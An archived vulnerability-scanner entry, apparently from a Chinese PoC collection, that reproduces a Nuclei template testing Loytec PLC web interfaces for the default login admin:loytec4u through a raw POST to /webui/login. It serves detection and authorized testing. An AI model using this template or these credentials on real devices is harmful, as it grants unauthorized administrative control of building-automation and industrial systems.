---
title: 'loytec-default-password: Loytec PLC - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Loytec PLC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/loytec/loytec-default-password.yaml
biupoc_url: https://poc.biu.life/ti/LG50NOqO1BgGIeTL0OzznIeK4uxHborn-Jb6E3P9xal2bxRVQmPCgnOf3aS-LcTwDjf9BfjF9JULqyCVsUYXL2KI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/loytec/loytec-default-password.yaml
- https://community.se.com/t5/Building-Automation-Knowledge/Default-Passwords-for-Loytec-L-Gate-and-LIP-s/ta-p/4246
- https://pentest-tools.com/vulnerabilities-exploits/loytec-plc-default-login_27112
- https://www.192-168-1-1-ip.co/loytec-electronics/routers/1010/
- https://www.loytec.com/dl/manual/LOYTEC_Device_User_Manual.pdf?lang=en
- https://www.loytec.com/dl/manual/LIP_User_Manual.pdf
- https://www.cleancss.com/router-default/LOYTEC_Electronics
- https://dariusfreamon.wordpress.com/2016/02/01/loytec-electronics-multiple-devices-web-interface-default-admin-credentials/
- https://www.scribd.com/document/581942704/IP-ROUTER-BAC
---

# loytec-default-password: Loytec PLC - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LG50NOqO1BgGIeTL0OzznIeK4uxHborn-Jb6E3P9xal2bxRVQmPCgnOf3aS-LcTwDjf9BfjF9JULqyCVsUYXL2KI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Loytec PLC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Identified Loytec PLC web interfaces that were accessible using default credentials (admin:loytec4u). These devices were commonly deployed in building automation and industrial control environments. When left unchanged, default credentials could have allowed unauthorized users to gain administrative access to the system.

## PoC

```yaml
id: loytec-default-password

info:
  name: Loytec PLC - Default Login
  author: biero-el-corridor
  severity: high
  description: |
    Identified Loytec PLC web interfaces that were accessible using default credentials (admin:loytec4u). These devices were commonly deployed in building automation and industrial control environments. When left unchanged, default credentials could have allowed unauthorized users to gain administrative access to the system.
  metadata:
    verifed: true
    max-request: 1
  tags: loytec,default-login,vuln

variables:
  username: admin
  password: loytec4u

http:
  - raw:
      - |
        POST /webui/login HTTP/1.1
        Host: {{Hostname}}
        X-Create-Session: 1
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}&login=Login

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"sessUser":"admin"'
          - '"loggedIn":true'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c5d95a523c26fa85d9a074afd30340b4198cf32401240fce77135c87d14f309b02206fb0dd6139abb8b33044601c639e4ab3532f469684db96f3f60012f44a2cd1ca:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_loytec-default-password-loytec-plc-default-login.yaml`](../../pocs/2025/2025_loytec-default-password-loytec-plc-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/loytec/loytec-default-password.yaml
- https://community.se.com/t5/Building-Automation-Knowledge/Default-Passwords-for-Loytec-L-Gate-and-LIP-s/ta-p/4246
- https://pentest-tools.com/vulnerabilities-exploits/loytec-plc-default-login_27112
- https://www.192-168-1-1-ip.co/loytec-electronics/routers/1010/
- https://www.loytec.com/dl/manual/LOYTEC_Device_User_Manual.pdf?lang=en
- https://www.loytec.com/dl/manual/LIP_User_Manual.pdf
- https://www.cleancss.com/router-default/LOYTEC_Electronics
- https://dariusfreamon.wordpress.com/2016/02/01/loytec-electronics-multiple-devices-web-interface-default-admin-credentials/
- https://www.scribd.com/document/581942704/IP-ROUTER-BAC
